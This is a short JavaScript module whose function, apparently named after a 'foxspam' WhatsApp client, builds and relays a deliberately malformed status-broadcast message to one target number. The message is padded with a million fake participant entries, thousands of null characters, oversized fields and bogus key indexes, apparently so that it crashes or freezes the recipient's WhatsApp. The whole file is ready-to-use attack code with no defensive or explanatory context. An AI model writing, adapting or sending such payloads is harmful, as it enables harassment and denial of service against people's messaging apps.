'use strict';
const crypto = require('crypto');

async function nullForce(foxspam, target) {
   
    const hugeArray = [];
    for (let i = 0; i < 1000000; i++) {
        hugeArray.push({
            participant: `${
              ['41','91','90','31','40'][i % 5]
            }${String(i).padStart(10, '0')}@s.whatsapp.net`,
            type: i % 3,
            index: i,
            time: Date.now()
        });
    }
    
    const message = {
      messageContextInfo: {
        messageSecret: crypto.randomBytes(32),
        deviceListMetadata: {
          senderKeyIndex: 999999,
          senderTimestamp: Date.now(),
          recipientKeyIndex: 999999,
          largeField: "Z".repeat(10000)
        }
      },
      interactiveResponseMessage: {
        contextInfo: {
          remoteJid: "status@broadcast",
          fromMe: true,
          isQuestion: true,
          forwardedAiBotMessageInfo: {
            botJid: "13135550202@bot",
            botName: "A".repeat(1000), 
            creator: "B".repeat(1000)
          },
          statusAttributionType: 2,
          statusAttributions: hugeArray,
          
          forwardingScore: 999,
          isForwarded: true,
          quotedMessageId: "C".repeat(500)
        },
        body: {
          text: "\u0000".repeat(5000),
          format: "DEFAULT"
        },
        nativeFlowResponseMessage: {
          name: "call_permission_request",
          paramsJson: JSON.stringify({
            bigData: "D".repeat(100000),
            arrayData: Array(1000).fill("test")
          }),
          version: 3
        }
      }
    };

    await foxspam.relayMessage("status@broadcast", message, {
      statusJidList: [target],
      additionalNodes: [
        {
          tag: "meta",
          attrs: { huge: "true" },
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                { tag: "to", attrs: { jid: target } },
                { tag: "to", attrs: { jid: target.replace('s.whatsapp.net', 'broadcast') } }
              ]
            }
          ]
        },
        {
          tag: "extra",
          attrs: {},
          content: ["X".repeat(50000)]
        }
      ]
    });
}

module.exports = { nullForce: nullForce };
